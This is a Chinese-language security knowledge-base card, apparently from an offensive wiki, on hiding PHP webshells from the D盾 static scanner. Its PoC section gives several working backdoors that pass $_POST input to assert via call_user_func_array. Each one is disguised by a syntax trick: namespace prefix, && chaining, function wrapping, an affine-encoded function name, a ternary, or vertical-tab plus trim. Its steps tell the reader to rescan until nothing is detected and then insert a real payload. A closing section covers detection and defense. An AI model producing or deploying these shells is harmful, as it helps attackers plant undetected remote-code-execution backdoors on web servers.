---
id: web-php-rce-webshell-callback-blacklist-syntax-evasion-dshield
title: PHP WebShell 免杀：静态查杀把回调函数本身列入黑名单时，用命名空间前缀、&& 链、函数封装、运行时编码、三元表达式与垂直制表符+trim 绕过 D盾
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-callback-function-blacklist-syntax-evasion
tags:
- php
- webshell
- av-bypass
- dshield
- callback
- static-scan
- obfuscation
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1244
  verified_at: '2026-12-14T10:57:57+08:00'
  notes: '已对照原文与9张截图核对：基线 call_user_func_array(''assert'',...) 报4级可疑、变量代换后报2级、各语法变换（&&链、反斜杠、函数封装、仿射编码 assert、三元、垂直制表符+trim）0检出，均与原文一致；仿射 encode(''xhhfsw'')=assert 复算正确。原文 D盾 v2.1.5.4，未给受影响版本区间，versions 未设；仅有扫描截图无执行回显，confidence: medium 合理。'
url: /docs/web/php/rce/web-php-rce-webshell-callback-blacklist-syntax-evasion-dshield/
draft: false
kb_aliases:
- 回调函数黑名单绕过
- call_user_func_array 免杀
- D盾 回调函数可疑绕过
- 命名空间前缀免杀
- '&& 链式免杀'
- 三元表达式绕过变量代换
- 垂直制表符 trim 免杀
---

# 一句话结论

当静态查杀器（原文实测 D盾 v2.1.5.4）的规则把回调函数本身拉黑——文件里只要出现 `call_user_func_array` 等 callable 函数即报可疑——可以用一批不改变运行时语义的语法变换让规则失配：函数名前加命名空间反斜杠 `\`、用 `&&` 把赋值与回调调用串成单行表达式、把调用藏进参数化的自定义函数、用自写仿射变换在运行时拼出 `assert`、用三元表达式 `$a==$a?$a:$a` 破坏扫描器的变量代换、用垂直制表符前缀加 `trim` 拆分敏感字符串。原文对同一份基线木马（报 4 级可疑）逐一实测，上述手法扫描结果均为 0 检出，而传参执行功能不变。

# 原理

- **检测模型**：D盾 一类工具把回调函数（`call_user_func_array`/`call_user_func`/`array_map`/`array_filter`/`array_udiff`/`uasort`/`register_shutdown_function` 等）整体列入黑名单，出现即报可疑——基线 `call_user_func_array('assert', array($_POST['a']))` 被报 4 级。D盾 还会做简单变量代换：`$a=$_GET['a']; $b=$_POST['a']; call_user_func_array($a, array($b));` 被替换回实参后报 2 级；但它只做简单替换，不做复杂表达式求值。
- **混淆加密（第三方工具）**：用 PHP 脚本加密工具对整份马做变量名混淆 + 编码装载，扫描器不还原装载器逻辑即 0 检出；原理是把明文特征整体藏进运行时才解码的载荷。
- **`&&` 单行链**：`($a='assert')&&($b=$_POST['a'])&&call_user_func_array($a, array($b));` 把 `assert` 字面量与超全局参数拆成变量赋值，回调调用点只剩变量；规则匹配的是「回调函数 + 敏感实参」的组合形态，拆开后失配。`&&` 仅用于把三条赋值/调用表达式连在同一行按从左到右顺序执行。
- **命名空间前缀**：`\call_user_func_array(...)` 中的 `\` 表示全局命名空间，PHP 语义完全不变；但源码 token 从 `call_user_func_array` 变为 `\call_user_func_array`，按标识符边界匹配的黑名单规则漏报。
- **函数封装**：把回调调用放进自定义函数 `v01cano($aaa,$bbb){ call_user_func_array($aaa,$bbb); }`，顶层以变量形式传 callable 与参数；原文实测 0 检出，说明规则盯的是顶层调用点的实参形态，而不是函数体内的每个回调函数名。
- **自写编码函数**：用仿射变换 `chr((((ord(c)-97)*7+21)%26)+97)` 把 `assert` 编码成 `xhhfsw`，运行时 `encode('xhhfsw')` 还原出 `assert` 再交给回调；源码中不出现 `assert` 字面。
- **三元表达式**：针对 D盾 的简单变量代换，写 `call_user_func_array($a==$a?$a:$a, array($b));`；扫描器不会求值三元表达式，无法把 `$a` 代换成 `$_GET['a']`，规则失配，而运行时表达式恒等于 `$a`。
- **垂直制表符 + trim**：`$a="\x0Bassert"; call_user_func_array(trim($a), array($b));` 在字符串前加垂直制表符；D盾 不做 trim/控制字符规范化，看不到完整的 `assert`，运行时 `trim` 去掉控制字符后得到 `assert`。
- **共同本质**：检测层做的是局部字符串匹配与简单表达式代换，执行层按 PHP 语义运行；只要让源码文本与规则特征不一致、而运行时语义保持一致即可绕过。D盾 能代换简单变量却对三元表达式、函数返回值、trim 结果无能为力，正是静态分析的边界。

# 触发条件

- 查杀对象是静态文件扫描器，且其规则把回调函数本身列入黑名单、只做简单变量代换（原文为 D盾 v2.1.5.4）。
- 目标 PHP 环境支持对应 sink：原文 `assert` 字符串执行适用于 PHP 5.x（PHP 7 需 `zend.assertions=1`；PHP 8 起 assert 不再求值字符串，需换 `system`/`passthru`/`eval` 变体）。
- webshell 文件能落地并被 PHP 解析（上传、写入、文件包含等前置独立）；请求参数可控。
- 对 RASP、内存行为、流量检测无效。

# 利用步骤

1. 写基线 `<?php call_user_func_array('assert', array($_POST['a'])); ?>`，用 D盾 扫描确认回调函数被拉黑（原文报 4 级可疑）。
2. 逐一套用语法变换并用同一扫描器复扫至 0 检出：整文件混淆加密、`&&` 链、`\` 命名空间前缀、自定义函数封装、仿射编码 `assert`、三元表达式、垂直制表符 + trim（原文均实测 0 检出）。
3. 用密码 `a` 传入 `a=phpinfo();` 验证执行，再替换为实际 payload；必要时叠加多种手法以对抗规则库更新。

# PoC

基线（D盾 报 4 级可疑）：

```php
<?php
call_user_func_array('assert', array($_POST['a']));
```

`&&` 单行链：

```php
<?php
($a = 'assert') && ($b = $_POST['a']) && call_user_func_array($a, array($b));
```

命名空间前缀：

```php
<?php
\call_user_func_array('assert', array($_POST['a']));
```

函数封装：

```php
<?php
function v01cano($aaa, $bbb) {
    call_user_func_array($aaa, $bbb);
}
v01cano('assert', array($_POST['a']));
```

自写仿射变换（`xhhfsw` 经 encode 还原为 `assert`）：

```php
<?php
function encode($para0) {
    $m = strtolower($para0); $a = 7; $b = 21; $c = "";
    for ($i = 0; $i < strlen($m); $i++)
        $c .= chr((((ord(substr($m, $i, 1)) - 97) * $a + $b) % 26) + 97);
    return $c;
}
call_user_func_array(encode('xhhfsw'), array($_POST['a']));
```

三元表达式（防变量代换）与垂直制表符 + trim：

```php
<?php
$a = $_GET['a']; $b = $_POST['a'];
call_user_func_array($a == $a ? $a : $a, array($b));   // url: ?a=assert

// 或
$b = $_POST['a']; $a = "\x0Bassert";
call_user_func_array(trim($a), array($b));
```

原文仅给出扫描结果截图（0 检出）与「密码 a」的使用约定，未给执行回显截图。

# 变体与关联

- [[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]：函数名分片重建 + 冷门回调 sink + goto 分层的系统化免杀；本卡针对「回调函数本身被拉黑」的语法层规避（命名空间前缀、`&&` 链、三元、垂直制表符），手法不同、可叠加。
- [[web-php-rce-webshell-strrot13-explode-class-assert-evasion]]：str_rot13/explode 运行时还原 `assert` + 类封装；本卡的仿射变换属同类「运行时拼名」变体，编码函数可互换。
- [[web-php-rce-webshell-callback-wrapper-variable-function-regex-bypass]]：反向场景——正则拦截 `$变量(...)` 时改用 call_user_func_array；本卡是 call_user_func_array 自身被拉黑时如何保留回调调用能力。
- [[web-php-rce-webshell-nested-block-magical-method-dshield-evasion]]：类/魔术方法/多层嵌套包裹；本卡的函数封装手法与其同源。
- [[web-php-rce-webshell-invisible-char-variable-name-regex-bypass]]：不可见字符使结构正则失配，与本卡垂直制表符 + trim 同类（目标不同：变量名 vs 函数名字符串）。
- 边界：结论依赖 D盾 具体版本规则库（原文 v2.1.5.4），规则更新后个别手法可能失效；所有手法都只对抗静态扫描。

# 检测与防御

- 静态检测：对回调函数 token 做规范化——去命名空间前缀、去空白/控制字符、对字面量先 trim 再匹配；对 `&&`、三元表达式、函数返回值等做常量折叠与数据流分析，识别「编码函数（仿射/ROT13/base64）结果被传入 callable 参数」的组合；不要只看回调函数的明文实参。
- 动态检测：PHP-FPM/RASP hook `call_user_func_array`/`call_user_func`/`assert`，监控请求参数进入动态调用链；网络侧识别蚁剑/冰蝎流量与异常 PHP 派生子进程。
- 防御：`disable_functions` 覆盖回调函数与最终执行函数；上传目录禁止 PHP 解析、Web 目录只读；用 AST/字节码语义级查杀替代纯正则，并配合文件完整性监控。
